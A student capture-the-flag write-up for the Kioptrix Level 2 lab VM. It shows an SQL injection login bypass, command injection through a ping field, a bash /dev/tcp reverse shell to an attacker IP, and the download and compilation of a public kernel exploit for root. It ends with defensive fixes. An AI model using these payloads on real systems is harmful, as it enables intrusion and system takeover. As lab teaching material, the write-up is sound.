# Kioptrix Level 2 — CTF Writeup

**Course:** Cyber Defense I — Arkansas Tech University
**Target:** 192.168.1.119
**Result:** Root access obtained.

> **AI disclosure:** AI was used to help explain the mechanics of the
> reverse shell command (how the TCP redirection works) and to help confirm
> system-info enumeration commands. All commands below were run and
> verified by me.

---

## Executive Summary

This engagement found a web login form vulnerable to SQL injection, which
bypassed authentication entirely. Behind that login was an admin console
that let authenticated users "ping" a machine on the network, a feature
that passed raw input straight to a shell command. That command injection
flaw was used to open a reverse shell back to the attacking machine, and a
known local kernel exploit was then compiled and run to escalate to root.

**Risk: High.** An unauthenticated SQL injection vulnerability led to
command injection and then full system compromise.

---

## Recon

**Step 1 — Host discovery and port scan**

```bash
sudo arp-scan 192.168.1.0-192.168.1.250
nmap -p- 192.168.1.119
```

Identified the target at `192.168.1.119`, with ports 80 and 443 open,
enough evidence to expect a website.

---

## Exploitation — Authentication Bypass

**Step 2 — SQL injection login bypass**

Browsing to `192.168.1.119` returned a "Remote System Administration
Login" page. Testing a classic SQLi bypass payload in the username field:

```
'or'1'='1'#
```

This bypassed the login entirely and landed on a "Basic Administrative Web
Console" with a feature to "Ping a Machine on the Network."

**Why this worked:** the login query was almost certainly built by
concatenating the username directly into a SQL `WHERE` clause. The payload
turns the condition into something always true (`1=1`), and `#` comments
out whatever the original query expected after it, so the password check
never actually runs.

---

## Exploitation — Command Injection → Reverse Shell

**Step 3 — Testing the ping feature**

```
192.168.1.119; id
```

Returned the output of `id` alongside the ping results, confirming the
input field passes straight to a shell command with no sanitization.
Chaining a second command with `;` is all it takes.

**Step 4 — Reverse shell**

Started a listener on the attacking machine:

```bash
nc -lvp 8080
```

Then submitted this as the "ping" input:

```
192.168.1.119; bash -i >& /dev/tcp/192.168.1.1/8080 0>&1
```

**What this command actually does:** `bash -i` starts an interactive shell.
`/dev/tcp/192.168.1.1/8080` isn't a real file. It's a Bash feature that
opens a TCP connection to that IP and port. `>&` redirects both stdout and
stderr into that connection, and `0>&1` redirects stdin to come from the
same place. The net effect: a live shell on the target, fully piped
through the network connection my `nc` listener was waiting on.

Result: an interactive shell on the target as the web server's user.

---

## Privilege Escalation — Local Kernel Exploit

**Step 5 — System enumeration**

```bash
lsb_release -a
uname -a
```

Identified the target as CentOS 4.5, running Linux kernel 2.6.9, an old
kernel with known public exploits.

**Step 6 — Finding an exploit**

```bash
searchsploit centos 2.6
```

Returned a list of matching exploits for this kernel/OS combination. Given
the class walkthrough's direction, the exploit at `linux/local/9545.c` was
selected.

**Step 7 — Getting the exploit onto the target**

```bash
searchsploit -m 9545.c
python3 -m http.server 80
```

On the target shell:

```bash
cd /tmp
wget http://192.168.1.1/9545.c
chmod +x 9545.c
which gcc
```

`/tmp` was used specifically because it's world-writable and didn't
require elevated permissions to drop a file there. A simple Python HTTP
server on the attacking machine made the exploit source available for
`wget` to pull over.

**Step 8 — Compiling and running**

```bash
gcc 9545.c -o notmalware
./notmalware
```

The exploit compiles cleanly against the target's own kernel headers
(since it's running on the target), producing a working binary. Running it
returned a root shell, confirmed with `whoami` returning `root`.

---

## Key Lessons

| Mistake / gap | Correction |
|---|---|
| Didn't fully explain the TCP redirect mechanics on the first write of this step | Broke it down piece by piece (interactive shell, the `/dev/tcp` pseudo-file, stdout/stderr/stdin redirection) rather than just pasting the command |
| Jumped straight to compiling the exploit without confirming `gcc` existed | Checking `which gcc` first avoids wasting time if the compiler isn't present on the target |

## Fix / Defensive Recommendations

- **Input validation:** the login form needed parameterized queries, not
  string-concatenated SQL. This is the same root cause as the Mercury box.
- **Command injection:** the "ping" feature should never pass raw user
  input to a shell. If a ping feature is needed, validate the input is a
  well-formed IP/hostname and use a language-level networking call instead
  of shelling out.
- **Patch management:** a 2.6.9 kernel with a known, publicly available
  local privilege escalation exploit should have been patched or replaced
  long before this system was exposed to any network.

---

## Skill Check

Before the next writeup, answer this yourself:

> Why did the reverse shell command use `/dev/tcp/` instead of actually
> creating a file, and what would happen if the listener (`nc -lvp 8080`)
> wasn't running yet when the command was submitted?

(Answer: `/dev/tcp/<ip>/<port>` is a Bash-specific special path that, when
opened, creates a live TCP connection rather than reading an actual file.
Nothing is written to disk. If no listener was running on the other end,
the connection attempt would simply fail or hang, since there'd be nothing
accepting it.)
